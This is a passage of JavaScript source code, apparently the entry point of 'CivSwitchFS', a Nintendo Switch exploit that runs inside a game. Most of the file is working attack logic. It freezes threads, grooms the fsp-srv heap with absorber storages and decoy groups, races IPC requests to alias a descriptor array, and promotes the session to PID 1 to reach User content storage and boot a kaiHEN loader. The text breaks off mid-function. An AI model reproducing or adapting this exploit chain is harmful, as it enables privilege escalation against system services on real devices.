/*
 * Promote the game's fsp-srv identity to PID 1, prove that User content storage
 * opens, and keep the promoted session reachable as `globalThis.fspSrv`.
 *
 * README.md covers usage. HOW_IT_WORKS.md walks the exploit itself.
 */

import coreRuntime, {waitMs} from "./core/runtime.mjs";
import {createFspIdentityConfig, DEFAULT_TRIGGER_DELAY_NS,
    LOG_RELAY_HOST, LOG_RELAY_PORT, VERBOSE_LOGGING} from "./core/config.mjs";
import {
    borrowRawThreadScheduling,
    openFspSessions,
    createScratchTree,
    openStorageAndClones,
    openTriggerHandles,
    allocatePacketBuffers,
    buildIpcRequests,
    checkPathPair,
    applyCmifContexts,
    prepareWaveInfrastructure
} from "./core/steps/setup.mjs";
import {
    prepareCandidateStorage,
    prepareDirectAliasState,
    installDirectPin,
    installCacheAlias,
    closeCandidateAnchor,
    closeAnchorDecoy,
    discardAnchorDecoy,
    openAliasAbsorber,
    openAnchorDecoy,
    openCandidateAnchor
} from "./core/steps/alias.mjs";
import {cleanupRegimeDrain, runRegimeGate, runRetryDrain} from "./core/steps/regime.mjs";
import {
    prepareReleaseNeighbors,
    captureReleaseBaseline,
    releaseNeighborsAndFindPointers,
    qualifyAddressPlan
} from "./core/steps/discovery.mjs";
import {
    retireCandidateCacheAndClose,
    cleanupScratchAndHandles,
    runHoleCleanupHandler,
    formatUnsafeState
} from "./core/steps/cleanup.mjs";
import {createFspIdentityHelpers} from "./core/helpers/index.mjs";
import {canSafelyRetryAttempt, isSafeToRestartAfterFailure} from "./core/helpers/safety-verdict.mjs";
import {runPromotionStep} from "./core/steps/promotion.mjs";
import {releaseClassPageBursts} from "./core/helpers/class-page.mjs";
import {launchVmCopyWavePool, stopVmCopyWaveExecutor} from "./core/helpers/wave-vm.mjs";
import {createVmCopySeriesExecutor} from "./core/helpers/wave-vm-series.mjs";
import {
    aliasStorageLabel,
    formatAddressResults,
    formatAliasInstallResult,
    formatAliasPrefixProbe,
    formatAliasReadbackVerdict,
    formatAliasResult,
    formatAliasTiming,
    formatClassPageBurstSummary,
    formatCleanupResult,
    formatCode,
    formatFailureSuffix,
    formatPromotionPidSummary,
    formatPromotionResult,
    formatPromotionUserTestSummary,
    formatRetirementResult,
    formatRunFailureSummary,
    formatStorageReadProtocol,
    formatAttemptStateLine,
    formatRegimeLine,
    formatHeapCounter,
    formatHeapTraceLine,
    formatCounterDeltaVector,
    formatCounterVector,
    formatOpenFootprint,
    heapCounterAt
} from "./core/log-format.mjs";
import {
    setVerboseLogging,
    isVerboseLogging,
    log,
    logMilestone,
    verboseLog
} from "./core/logger.mjs";
// The autoloader overlay: after promotion succeeds it prepares and boots
// kaiHEN inside the elevated window. Upstream's core.js does not know about
// it, so the two edits that wire it in live here.
import {run as runAutoloaderStage} from "./core/autoloader.mjs";
// The panel is the autoloader's shared surface (packages/userland/lib/ui.mjs),
// not the FS payload's own <pre>. It is required: a second, half-working log
// surface is worse than a clear failure because it looks like the product.
import {installAutoloaderUI} from "./core/ui.mjs";
import {
    clearVisualLog,
    installRunInputControls,
    installLoaderLogPatch
} from "./core/visuals.mjs";

const {
    TICK_CALIBRATION_KEEP_WITHIN,
    allocPage,
    beginAllocationTracking,
    calibrateSystemTickFrequency,
    checkWindow,
    closeHandle,
    endAllocationTracking,
    extractRoleTimings,
    formatTickHz,
    frameArgSlot,
    freeTrackedAllocations,
    ipcStorageRead,
    openContentStorage,
    readAllocationCounters,
    write64
} = coreRuntime;

/*
 * Attempts a production run may spend. Every attempt fires the same shot (one held class-2 page,
 * aim 0x670), so the budget is the retry count for a boot whose heap misses or whose address
 * stage finds nothing.
 */
const BASE_ATTEMPTS = 5;
const RETRY_PAUSE_MS = 100;

/*
 * Extra absorbers a rescue attempt may open inside the anchor window. A clean miss with every
 * witness unchanged is the family where the class-51 stock kept every open on stock chunks.
 * The class-55 slab (five chunks) carves before the class-51 one at the sixth content storage
 * open and would push the class-51 slab three pages above the anchor; the rescue holds a decoy
 * reservation group below the anchor and releases it before that open so the class-55 carve
 * takes the decoy's block instead of the front. With the decoy, one rescue attempt can spend
 * up to five extras (ten content storages open at once, the session's ten-storage table) and
 * cover stock up to 9. The clean miss jumps three extras at a time, so the base attempts
 * cover stock 5 to 9 in two rescue attempts instead of stopping at 6.
 *
 * This rescue is only valid when the first absorber did NOT carve the class-51 slab: if it
 * carved, chunk 0 is already the right candidate placement, and keeping that absorber open
 * shifts the candidate to a later chunk where the fixed 0x670 aim cannot land.
 */
const STOCK_RESCUE_MAX_EXTRAS = 5;
const STOCK_RESCUE_EXTRAS_STEP = 3;

/* The class-55 slab holds five chunks; the sixth content storage open is where it carves. */
const CLASS55_SLAB_CHUNKS = 5;

// ----- Entry point -----

export async function run() {
    // Mount the autoloader panel before anything else installs a log surface:
    // installLoaderLogPatch() defers to it, and the panel is the only surface
    // this product shows.
    const ui = typeof installAutoloaderUI === "function"
        ? installAutoloaderUI() : null;

    if (!ui) {
        throw new Error("autoloader panel unavailable: cannot report progress");
    }

    /*
     * Built first: it decides whether the log panel is installed, and the patch has to be in
     * place before the first line the run writes.
     */
    const defaultTimingConfig = createFspIdentityConfig();

    installLoaderLogPatch({overlay: defaultTimingConfig.LOG_VISUAL_OVERLAY !== false});

    let logRelay = null;
    let previousLog = null;

    /*
     * The build injects the PC address when the run passes `--relay <pc-ip>`; the config value
     * is the fallback for a bundle built without one. A host is the whole switch, so nothing
     * separate can enable a relay that has no address to send to.
     */
    const relayHost = globalThis.__CIVSWITCHFS_RELAY_HOST__ || LOG_RELAY_HOST;
    const relayPort = globalThis.__CIVSWITCHFS_RELAY_PORT__ || LOG_RELAY_PORT;

    if (relayHost) {
        logRelay = openLogRelay(relayHost, relayPort);

        if (logRelay) {
            sendLogRelay(logRelay, "[relay] connected");

            previousLog = globalThis.log;
            const relayLog = function (...args) {
                sendLogRelay(logRelay, String(args[0]));
                return previousLog.apply(this, args);
            };
            relayLog.clear = previousLog.clear;
            relayLog.requestFrame = previousLog.requestFrame;
            globalThis.log = relayLog;
        }
    }

    const previousVerboseLogging = setVerboseLogging(VERBOSE_LOGGING || logRelay !== null ||
    globalThis.__CIVSWITCHFS_FORCE_VERBOSE__ === true);
    // A run starts without a follow-up snapshot; promotion publishes it only
    // after the PID writes and the User storage proof succeed.
    globalThis.fsKaihen = null;
    const runControl = {
        stopRequested: false,
        stopLogPromise: Promise.resolve(),
        verbosityLogPromise: Promise.resolve(),
        currentAttempt: 0,
        runStartedAt: null,
        /* The pin cost a wave measured, kept across attempts because it is a build property. */
        pinCostReference: null,
        /* Handles that answered ResultBusy once; the kernel will not pause them on later freezes. */
        busyThreadHandles: new Set(),
        /* Extra absorber storages armed by a clean miss; kept across attempts like the pin cost. */
        stockRescueExtras: 0,
        /* The attempt that ended the loop, read once after it returns for the run summary. */
        lastAttemptResult: null
    };
    let inputControls = null;
    const runTotals = {
        aliasAttempts: 0,
        aliasConfirmed: 0,
        aliasOriginal: 0,
        aliasDisplaced: 0,
        aliasReadbackFailed: 0,
        aliasHitBursts: [],
        addressAttempts: 0,
        addressQualified: 0,
        pidPromotionVerified: 0,
        wavesAttempts: 0,
        wavesPin: 0,
        wavesCopy: 0
    };

    try {
        inputControls = installRunInputControls({
            onToggleVerbose() {
                const enabled = !isVerboseLogging();
                setVerboseLogging(enabled);
                let message;

                if (enabled) {
                    message = "Verbose logging enabled (controller Y switches to normal).";
                } else {
                    message = "Normal logging enabled.";
                }

                queueVerbosityMessage(runControl, message);
            },
            onStop() {
                if (runControl.stopRequested) {
                    return;
                }

                runControl.stopRequested = true;
                runControl.stopLogPromise = log("B/cancel pressed: stop requested. The current wave, if any, will finish; no further waves or attempts will launch.")
                    .catch(() => {});
            }
        });

        await log("==========================\n" +
            "CivSwitchFS (reworked) by Nerisma\n" +
            "Thanks to Slapah, Pepsipu, Kurumuz, Alula and Solanum\n" +
            "==========================");

        /*
         * Measure the tick rate before any wave, because every span the gates compare is
         * converted with it. Two lines of log and 30 ms of sleep buy a build-independent
         * definition of "300 microseconds". The calibration itself runs on every run; only its
         * line moves to verbose.
         */
        const tickCalibration = calibrateSystemTickFrequency();
        const tickCalibrationMessage = formatTickCalibration(tickCalibration);

        /*
         * Everything below describes the run, not what the run found: the logging mode, the tick
         * rate the gates converted with, the run's name and its settings. A production run keeps
         * them off the screen so the first attempt starts four lines higher; a bench, a relayed run
         * and a verbose run keep writing them, and those are the logs read weeks later
         * (`RUN_INTENT`, `tools/analyse-runs.mjs`).
         */
        if (isVerboseLogging()) {
            await verboseLog("Verbose logging is on (controller Y toggles the mode).");
            await verboseLog(tickCalibrationMessage);

            for (const contextLine of formatRunContext(defaultTimingConfig)) {
                await verboseLog(contextLine);
            }
        } else if (!tickCalibration.ok) {
            /*
             * A run that measured no usable rate keeps the built-in one, and every timing gate then
             * compares spans converted with a rate this build may not have. That anomaly belongs on
             * screen even when the rest of the run is quiet.
             */
            await log(tickCalibrationMessage);
        }

        const regimeGate = await runRegimeGate({config: defaultTimingConfig});

        if (!regimeGate.ok) {
            await log("REGIME GATE: setup failure (" + String(regimeGate.error) +
                "), the run stops before any attempt.");
            return;
        }

        /* The attempt loop keeps the drain card while the boot gate played no phase: a retry
         * whose attempt readback did not confirm the alias gets it before the next attempt. */
        const drainState = {played: regimeGate.played === true, passes: 0};

        await log("Starting attempts.");

        await runAttemptLoop({defaultTimingConfig, runControl, runTotals, drainState});

        /* The drain files, gate or retry pass, go back only here, after the attempts: deleting
         * them inside the gate would feed the next cycle's create through the deferred returns,
         * which is the recycling the monotonic cycle exists to avoid. */
        await cleanupRegimeDrain();

        // autoloader-followup: the kaiHEN stage runs after the attempt loop
        // and the retained-session cleanup have verified. It consumes the
        // fsKaihen snapshot published by promotion and re-arms the endpoint.
        await runAutoloaderFollowup(runControl);

        if (defaultTimingConfig.BENCH_STOP_AFTER === "alias") {
            await log(formatBenchAliasSummary(runTotals, runControl.currentAttempt));
        } else {
            await logRunFailureSummary({runControl, runTotals});
        }
    } catch (error) {
        await log("Unexpected error. Checking cleanup status.");

        if (isVerboseLogging()) {
            await verboseLog("Workflow error: " + String(error?.message || error));
        }
    } finally {
        await waitMs(0);
        try {
            await runControl.verbosityLogPromise;

            if (runControl.stopRequested) {
                await runControl.stopLogPromise;
            }
        } finally {
            inputControls?.clearRunActions?.();
            inputControls?.dispose?.();
            setVerboseLogging(previousVerboseLogging);

            if (previousLog) {
                globalThis.log = previousLog;
            }

            closeLogRelay(logRelay);
        }
    }
}

// ----- Attempt retry loop -----

/** Run attempts until one succeeds, the state turns unsafe, the user stops the run, or the retry limit is reached. */
async function runAttemptLoop({defaultTimingConfig, runControl, runTotals, drainState}) {
    const hitReplayAttempts = Number.isInteger(defaultTimingConfig.HIT_REPLAY_ATTEMPTS) &&
        defaultTimingConfig.HIT_REPLAY_ATTEMPTS > 0 ? defaultTimingConfig.HIT_REPLAY_ATTEMPTS : 0;
    let attemptLimit = BASE_ATTEMPTS;
    let replayArmed = false;

    for (let attempt = 1; attempt <= attemptLimit; attempt++) {
        if (runControl.stopRequested) {
            return;
        }

        if (runControl.runStartedAt === null) {
            runControl.runStartedAt = Date.now();
        }

        await logMilestone("======== ATTEMPT " + attempt + " ========");

        runControl.currentAttempt = attempt;

        if (isVerboseLogging()) {
            await verboseLog("Cache floors: window=0x" +
                defaultTimingConfig.WINDOW_MINIMUM_CACHE_HELD.toString(16) +
                " · field=0x" + defaultTimingConfig.FIELD_MINIMUM_CACHE_HELD.toString(16));
        }

        if (runControl.stopRequested) {
            return;
        }

        // An unsafe verdict belongs to the attempt that printed it.
        globalThis.__CIV_UNSAFE_STATE__ = false;
        const result = await runTrackedAttempt(runControl);

        runControl.lastAttemptResult = result;
        accumulateRunTotals(runTotals, result);

        if (runControl.stopRequested || result.stoppedByUser) {
            await logSafeRestartStatus(result);
            return;
        }

        if (result.permissionProven) {
            if (result.promotionRestored && result.safeToRetry) {
                await log("Attempt complete.");
            }

            await logSafeRestartStatus(result);
            return;
        }

        if (!result.safeToRetry) {
            return;
        }

        const unsafeReadback = describeUnsafeReadback(result);

        if (unsafeReadback) {
            await log(unsafeReadback);
            await logSafeRestartStatus(result);
            return;
        }

        /*
         * A displaced readback is the one proof that the aim was longer than the distance: the
         * marker landed inside the array and the corridor already rewrote its first bytes. The
         * next attempt would aim the same longer shot into a corrupted slab, so the run stops
         * here instead of adding damage to a heap that is no longer the calibrated one.
         */
        if (result.aliasReadbackState === "displaced") {
            await log("The readback found the marker inside the descriptor array: this aim was longer than the distance, so the copy already rewrote the array. Stopping instead of shooting the same shot again.");
            await log("State is safe to restart, but the heap is no longer the calibrated one: reboot the console hard (hold power 15 seconds) before the next run.");
            await logSafeRestartStatus(result);
            return;
        }

        /*
         * An `aliased` readback proves the shot reached the array's distance. The address
         * copies then run on the same heap, so a failure there says discovery missed, not that
         * the shot was wrong: the run gets HIT_REPLAY_ATTEMPTS extra attempts at the same shot.
         * One quota per run, so a boot whose address stage never qualifies cannot loop forever.
         */
        const hitNeedsReplay = result.aliasReadbackState === "aliased" &&
            (result.searchBlind === true ||
                (result.addressAttempted === true && result.addressQualified !== true));

        if (hitNeedsReplay && !replayArmed && hitReplayAttempts > 0) {
            const reason = result.addressFailureReason
                ? " (" + String(result.addressFailureReason).replace(/-/g, " ") + ")" : "";

            attemptLimit += hitReplayAttempts;
            replayArmed = true;
            await log("The alias hit, but the address stage was not qualified" + reason +
                ": the shot proved the geometry, so the run gets " + hitReplayAttempts +
                " extra attempts at the same shot instead of ending on the address miss.");
        }

        if (attempt === attemptLimit) {
            await log(formatRetryLimitSummary(attempt));
            await logSafeRestartStatus(result);
            return;
        }

        /*
         * A clean miss (readback original, total, no witness aliased) is the only outcome that
         * can mean the class-51 stock kept every anchor-window open on stock chunks. The next
         * attempt spends three more absorbers inside the window, and the one after that five:
         * with the decoy group diverting the class-55 slab carve, those two rescue attempts
         * cover stock 5 to 9. Working stocks never reach this branch because they hit.
         */
        if (isStockRescueMiss(result)) {
            const currentExtras = Number(runControl.stockRescueExtras) || 0;
            const nextExtras = Math.min(currentExtras + STOCK_RESCUE_EXTRAS_STEP, STOCK_RESCUE_MAX_EXTRAS);

            if (nextExtras > currentExtras) {
                runControl.stockRescueExtras = nextExtras;
                await log("Stock rescue: clean miss with no witness aliased; the next attempt opens " +
                    nextExtras + " extra absorber storage(s) inside the anchor window and holds a decoy group below the anchor.");
            }
        } else if (result.aliasReadbackState === "original" && result.absorberCarved === true) {
            /*
             * The absorber carved chunk 0, then normal mode closed it so the candidate took
             * that chunk. Keeping it open on a rescue retry would move the candidate array
             * away from the 0x670 landing spot, so a clean miss on this geometry must retry
             * the same normal placement instead of arming absorber extras.
             */
            if (Number(runControl.stockRescueExtras) > 0) {
                runControl.stockRescueExtras = 0;
            }
        }

        /*
         * The boot gate drains only when the starting level sits above the band, so a fresh boot
         * usually leaves the drain card unplayed. A retry whose attempt readback did not confirm
         * the alias spends it here. The blind and address retries stay out: their readback reads
         * `aliased`, and those either hit already or start beyond what the battery can close.
         */
        if (!drainState.played && result.aliasReadbackState !== "aliased") {
            drainState.passes += 1;
            await log("The alias was not confirmed on this attempt and the drain has not been played; draining the heap window before the retry.");
            const retryDrain = await runRetryDrain({config: defaultTimingConfig, pass: drainState.passes});

            drainState.played = retryDrain.played === true;

            if (retryDrain.ok === false) {
                await log("REGIME RETRY: drain setup failure (" + String(retryDrain.error) +
                    "); the retry runs unaided.");
            }
        }

        await waitMs(RETRY_PAUSE_MS);
    }
}

/**
 * A clean miss whose witnesses all stayed unchanged: the readback saw the array intact and the
 * attempt left no alias behind. That is the silhouette of a class-51 stock outside the handled
 * range, so the next attempt may spend extra absorbers in the anchor window.
 */
function isStockRescueMiss(result) {
    return result.aliasReadbackState === "original" &&
        result.aliasReadbackMiss === "total" &&
        result.absorberCarved === false &&
        !result.aliasSwapTarget;
}

/**
 * Name the readback outcomes that authorise no further attempt: a descriptor that moved, a state
 * the readback cannot tell, or a total miss with a moved canary (the readback primes two of the
 * ten descriptors, so a write past them reads total while the canary saw it). A hit, a clean miss,
 * a displaced readback (stopped by its own guard) and a run that never read a readback return null.
 */
function describeUnsafeReadback(result) {
    const state = result.aliasReadbackState;

    if (!state || state === "aliased" || state === "displaced") {
        return null;
    }

    const reboot = " Reboot the console hard (hold power 15 seconds) before the next run.";
    const canaryMoved = Number(result.canaryFlipWaves) > 0 ||
        Number(result.canaryTypeFlipWaves) > 0 || Number(result.canaryReadFailWaves) > 0;

    if (state === "original") {
        if (result.aliasReadbackMiss !== "total") {
            return "The readback found the array's bytes intact but a primed descriptor moved: the copy may have entered the descriptor array, so the run stops here instead of firing the same shot again." + reboot;
        }

        if (canaryMoved) {
            return "The readback missed below the array, but the canary moved: the copy may have landed past the primed slots, so the run stops here instead of firing the same shot again." + reboot;
        }

        return null;
    }

    return "The readback is " + state + ": the copy's landing cannot be told, so the run stops here." + reboot;
}

function accumulateRunTotals(runTotals, result) {
    if (result.aliasAttempted) {
        runTotals.aliasAttempts++;
    }

    if (result.aliasReadbackState === "aliased") {
        runTotals.aliasConfirmed++;

        if (Number.isSafeInteger(result.burstPages) && result.burstPages >= 0) {
            runTotals.aliasHitBursts.push(result.burstPages);
        }
    } else if (result.aliasReadbackState === "original") {
        runTotals.aliasOriginal++;
    } else if (result.aliasReadbackState === "displaced") {
        runTotals.aliasDisplaced++;
    } else if (result.aliasReadbackState) {
        runTotals.aliasReadbackFailed++;
    }

    if (result.addressAttempted === true) {
        runTotals.addressAttempts++;
    }

    if (result.addressAttempted === true && result.addressQualified === true) {
        runTotals.addressQualified++;
    }

    if (result.pidPromotionVerified === true) {
        runTotals.pidPromotionVerified++;
    }

    if (result.pinWaves || result.copyWaves) {
        runTotals.wavesAttempts++;
        runTotals.wavesPin += result.pinWaves || 0;
        runTotals.wavesCopy += result.copyWaves || 0;
    }
}

// ----- Attempt execution -----

/**
 * Print the one-line run summary after the loop, when the last attempt is the failure that
 * ended it. A success already printed its proof, a stop belongs to the operator, a bench
 * prints its own summary, and verbose mode already carries the per-attempt detail.
 */
async function logRunFailureSummary({runControl, runTotals}) {
    const lastAttempt = runControl.lastAttemptResult;
    const summarize = Boolean(lastAttempt &&
        lastAttempt.permissionProven !== true &&
        lastAttempt.stoppedByUser !== true &&
        runControl.stopRequested !== true &&
        !isVerboseLogging());

    if (!summarize) {
        return;
    }

    const summary = formatRunFailureSummary(runTotals, lastAttempt, runControl.currentAttempt);

    if (summary) {
        await log(summary);
    }
}

function formatBenchAliasSummary(runTotals, attempts) {
    const bursts = Array.isArray(runTotals.aliasHitBursts) && runTotals.aliasHitBursts.length
        ? " · hit bursts=" + runTotals.aliasHitBursts.join(",") : "";

    return "BENCH alias readbacks: aliased=" + Number(runTotals.aliasConfirmed || 0) +
        " original=" + Number(runTotals.aliasOriginal || 0) +
        " displaced=" + Number(runTotals.aliasDisplaced || 0) +
        " failed=" + Number(runTotals.aliasReadbackFailed || 0) +
        " across " + Number(attempts || 0) + " attempts" + bursts + ".";
}

async function runTrackedAttempt(runControl = null) {
    coreRuntime.resetStorageReadProtocol();

    const attemptState = createAttemptState();

    const tracker = beginAllocationTracking();

    if (!tracker) {
        await log("Could not start an attempt. Stopping.");
        return attemptState;
    }

    let trackingEnded = false;
    let executionError = null;

    try {
        await runPayload(attemptState, runControl);
    } catch (error) {
        let errorName = "";

        if (error?.name && error.name !== "Error") {
            errorName = error.name + ": ";
        }

        executionError = errorName + String(error?.message || error);
        await log("Attempt failed: " + executionError + "; checking cleanup.");

        if (isVerboseLogging()) {
            await verboseLog("Attempt error: " + executionError);
        }
    } finally {
        try {
            await beginCleanupLog(attemptState);
            await thawThreadFreeze(attemptState, "attempt cleanup");
            await releaseHeldClassPages(attemptState, "attempt cleanup");
            await runHoleCleanupHandler(attemptState);
        } catch (error) {
            executionError = executionError ||
                "independent /hole cleanup threw: " +
                String(error?.message || error);

            if (isVerboseLogging()) {
                await verboseLog("Cleanup error: " + executionError);
            }
        } finally {
            trackingEnded = endAllocationTracking(tracker);
        }
    }

    const nativeMemory = releaseTrackedAttemptMemory(attemptState, tracker, trackingEnded);
    attemptState.safeToRetry = canSafelyRetryAttempt(attemptState, trackingEnded, nativeMemory);

    const attemptStatusMessage = createAttemptStatusMessage(attemptState, executionError, trackingEnded);

    if (attemptStatusMessage) {
        await logMilestone(attemptStatusMessage);

        if (attemptStatusMessage.startsWith("STATE IS UNKNOWN") ||
            attemptStatusMessage.startsWith("STATE IS UNSAFE") ||
            attemptStatusMessage.startsWith("STATE IS SAFE TO RESTART")) {
            // An unknown or unsafe verdict keeps the last word on screen.
            globalThis.__CIV_UNSAFE_STATE__ = true;
        }
    }

    await log(formatAttemptStateLine(attemptState, runControl?.currentAttempt));
    await log(formatRegimeLine(attemptState));

    const storageProtocol = coreRuntime.STORAGE_READ_PROTOCOL;

    if (isVerboseLogging()) {
        await verboseLog(formatStorageReadProtocol(storageProtocol));
    } else if (Number(storageProtocol?.missing) > 0) {
        await log("IPC PROTOCOL: " + Number(storageProtocol.missing) +
            " storage read replies were missing the SFCO header.");
    }

    // A retained promotion keeps its endpoint active on purpose.
    if (!attemptState.promotionRetained &&
        attemptState.retainedEndpointActive &&
        !attemptState.cacheRetirementVerified) {
        await log(formatUnsafeState("Retained endpoint is active and cache retirement failed."));
    }

    if (executionError) {
        if (isVerboseLogging()) {
            await verboseLog("Attempt ended after an error; retry checks are incomplete.");
        }
    }

    const completedWithCleanSession = Boolean(!executionError &&
        attemptState.permissionProven &&
        attemptState.promotionRetained &&
        attemptState.lightCleanupVerified &&
        attemptState.holeAbsentVerified &&
        trackingEnded);
    // The same temporary-cleanup proof the attempt status calls "Clean up
    // done.": either the primary light cleanup or the /hole fallback verified
    // the scratch cleanup. Anything weaker must keep the closing line held.
    attemptState.cleanSessionComplete = Boolean(!executionError &&
        attemptState.permissionProven &&
        attemptState.promotionRetained &&
        attemptState.holeAbsentVerified &&
        (attemptState.lightCleanupVerified || attemptState.holeCleanupVerified) &&
        trackingEnded);

    if (completedWithCleanSession) {
        await clearVisualLog();
        const elapsedSeconds = ((Date.now() - runControl?.runStartedAt) / 1000).toFixed(1);

        if (isVerboseLogging()) {
            await verboseLog("You just Civ Sevened your machine in " + elapsedSeconds + " s, congrats!");
            await verboseLog("Cleanup verified: the god fsp-srv handle and its storage remain.");
        }
    }

    return attemptState;
}

// ----- Single attempt pipeline -----

/**
 * Run one attempt in the production order: FSP resources and workers, direct
 * pin qualification, candidate storage, cache alias, discovery and PID 1 promotion.
 *
 * Every phase shares one `ctx`, which carries each handle and endpoint forward
 * and records how much cleanup the attempt already owes when a phase gives up.
 */
async function runPayload(attemptState, runControl = null) {
    const config = createFspIdentityConfig();

    if (!Number.isSafeInteger(attemptState.markerOffset)) {
        attemptState.markerOffset = config.MARKER_OFFSET;
    }

    /*
     * The burst count this attempt holds, so the line that carries the verdict also carries the
     * run size it was tried on.
     */
    attemptState.burstPages = config.CLASS_PAGE_BURST_PAGES;

    /*
     * A pin cost an earlier attempt measured is a build property, so it carries over: the
     * second attempt does not have to re-learn what the first one proved.
     */
    const learnedPinCost = Number(runControl?.pinCostReference);

    if (Number.isSafeInteger(learnedPinCost) && learnedPinCost > 0) {
        config.PINNING_ALLOCATION_BYTES = learnedPinCost;
        config.PINNING_COST_LOCKED = true;
    }

    /* `buildPlans` bakes the trigger delay into the worker's steps. */
    config.TRIGGER_DELAY_NS = DEFAULT_TRIGGER_DELAY_NS;
    attemptState.triggerDelayUs = Math.round(config.TRIGGER_DELAY_NS / 1000);

    if (isVerboseLogging()) {
        await verboseLog("Trigger delay: " + attemptState.triggerDelayUs + "µs after the guard signal.");
    }

    const helpers = createFspIdentityHelpers();

    if (typeof checkWindow !== "function" ||
        typeof extractRoleTimings !== "function") {
        await log("Timing support is unavailable. Stopping.");
        return;
    }

    const ctx = createAttemptContext({attemptState, config, helpers, runControl});
    const resources = await prepareFileSystemResources(ctx);

    if (!resources.ok) {
        return;
    }

    try {
        await runGuardedPhases(ctx);
    } finally {
        if (!ctx.cleanupAttempted) {
            await stopWithCleanup(ctx, {
                reason: "Workflow exited before its planned cleanup; attempting guarded cleanup.",
                workerStateSafe: ctx.workerStateSafe,
                domainSession: ctx.handles.domainSession || null
            });
        }
    }
}

/**
 * The phases that allocate workers and buffers. Each returns true to keep the
 * pipeline running, or false after cleaning up whatever it had already done.
 */
async function runGuardedPhases(ctx) {
    await applyThreadFreeze(ctx);

    if (!await openStorageAndWorkers(ctx)) {
        return;
    }

    if (!await prepareDirectPinPhase(ctx)) {
        return;
    }

    if (!await prepareCandidatePhase(ctx)) {
        return;
    }

    if (!await installAliasPhase(ctx, ctx.directAliasState)) {
        return;
    }

    if (ctx.config.BENCH_STOP_AFTER === "alias") {
        await log("BENCH: cache alias readback recorded; stopping this attempt before memory search.");
        await stopWithCleanup(ctx, {
            reason: "Bench stop after the cache alias; skipping the memory search, address qualification and promotion.",
            candidateCacheNeedsRetirement: Boolean(ctx.alias?.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.alias?.workerStateSafe === true
        });
        return;
    }

    if (!await runPointerSearchPhase(ctx)) {
        return;
    }

    if (!await qualifyAddressPhase(ctx)) {
        return;
    }

    if (!await promotePidOne(ctx)) {
        return;
    }

    await retireAndRunFinalCleanup(ctx);
}

// ----- Pipeline phases -----

/**
 * Prime and close content storages before the first attempt's baseline, to land the buffer
 * manager in the state every sweep attempt leaves behind: free high (~0x234000) and the window's
 * blocks recycled. The gesture is prepareReleaseNeighbors without the sweep: open, 16 block reads
 * of 0x4000, close. No write, no handle kept.
 */
async function warmupHeapBeforeAttempt(ctx) {
    const {config, handles} = ctx;
    const startedAt = Date.now();
    const primeBuffer = allocPage(0x1000);
    let primed = 0;
    let failed = 0;

    if (!primeBuffer) {
        await log("HEAP WARMUP: skipped (no prime buffer).");
        return;
    }

    for (let storageIndex = 0; storageIndex < config.WARMUP_NEIGHBORS; storageIndex++) {
        const storageHandle = openContentStorage(handles.rootSession);

        if (!storageHandle) {
            failed++;
            break;
        }

        let primeOk = true;

        for (let blockIndex = 0; blockIndex < config.WARMUP_PRIME_BLOCKS; blockIndex++) {
            const readResult = ipcStorageRead(storageHandle, blockIndex * config.CONTROL_SIZE, 16, primeBuffer);

            if (readResult.error !== 0) {
                primeOk = false;
                break;
            }
        }

        closeHandle(storageHandle);

        if (!primeOk) {
            failed++;
            break;
        }

        primed++;
    }

    if (isVerboseLogging()) {
        await verboseLog("HEAP WARMUP: primed=" + primed + "/" + config.WARMUP_NEIGHBORS +
            " failed=" + failed + " · blocks=" + config.WARMUP_PRIME_BLOCKS +
            " · " + (Date.now() - startedAt) + " ms");
    }
}

/**
 * S1 to S3 plus the heap baseline: everything an attempt needs before any worker
 * exists. Most failures here return `{ok: false}` and let the caller finish the
 * attempt. The one path that opened a session without cleanup access closes the
 * handles it holds first.
 */
async function prepareFileSystemResources(ctx) {
    const {attemptState, config, helpers} = ctx;

    await log("Preparing file-system access and save data...");

    const schedulingResult = await borrowRawThreadScheduling();

    if (!schedulingResult?.ok) {
        await log("Could not prepare worker scheduling.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(schedulingResult));
        }

        return {ok: false};
    }

    ctx.rawScheduling = schedulingResult.rawScheduling;

    const sessionSetup = await openFspSessions({helpers});

    if (!sessionSetup?.ok) {
        await log("Could not open the required file systems.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(sessionSetup));
        }

        return {ok: false};
    }

    const sessionHandles = {...sessionSetup.handles,
        preserveTemporaryHandleForCleanup: true};

    Object.assign(ctx.handles, sessionHandles);
    ctx.pktBuf = sessionSetup.pktBuf;
    attemptState.holeCleanupHandle = ctx.handles.temporaryHandle || 0;

    if (!attemptState.holeCleanupHandle) {
        await log("Cleanup access is unavailable. Stopping safely.");
        await beginCleanupLog(attemptState);
        helpers.cleanup(ctx.handles);
        return {ok: false};
    }

    if (ctx.runControl?.currentAttempt === 1) {
        await warmupHeapBeforeAttempt(ctx);

        /*
         * Counter 3 is a floor, not a counter (ALLOC-91): the first read after the warm-up still
         * carries the low watermark left by the priming reads and clears it to the current free;
         * the baseline read that follows is the honest one and sees the free the closed storages
         * gave back. No allocation happens between the two reads.
         */
        readAllocationCounters(ctx.handles.rootSession, ctx.pktBuf);
    }

    ctx.heapBaseline = readAllocationCounters(ctx.handles.rootSession, ctx.pktBuf);
    ctx.attemptState.baselineVector = ctx.heapBaseline;
    await logHeapBaseline(ctx.heapBaseline);

    const scratch = await createScratchTree({
        config, helpers,
        savedHandle: ctx.handles.savedHandle,
        temporaryHandle: ctx.handles.temporaryHandle,
        handleResources: ctx.handles
    });

    if (!scratch?.ok) {
        await log("Could not prepare temporary save data.");

        if (isVerboseLogging()) {
            await verboseLog(formatFailureSuffix(scratch));
        }

        return {ok: false};
    }

    ctx.scratch = scratch;
    return {ok: true};
}

/**
 * S4 to S10: storage handles, IPC packets and the wave infrastructure. This is
 * also the exploit's allocation order, so moving one call changes the heap shape
 * the race depends on.
 */
async function openStorageAndWorkers(ctx) {
    const {config, helpers, handles, scratch} = ctx;

    /*
     * A guard borrowed from a path slot needs its own save clone: those slots hold root
     * clones, and a rename there is refused before it reaches the save directory.
     */
    const borrowedGuards = (config.GUARD_ROLES || [])
        .filter(role => role >= 2 && role <= 5).length;
    const storageSetup = await openStorageAndClones({
        helpers, SCRATCH_DIR: scratch.SCRATCH_DIR,
        pktBuf: ctx.pktBuf,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        handleResources: handles,
        extraSaveClones: borrowedGuards
    });

    if (!storageSetup?.ok) {
        ctx.cleanupAttempted = true;
        await log("Could not prepare storage access.");

        if (isVerboseLogging()) {
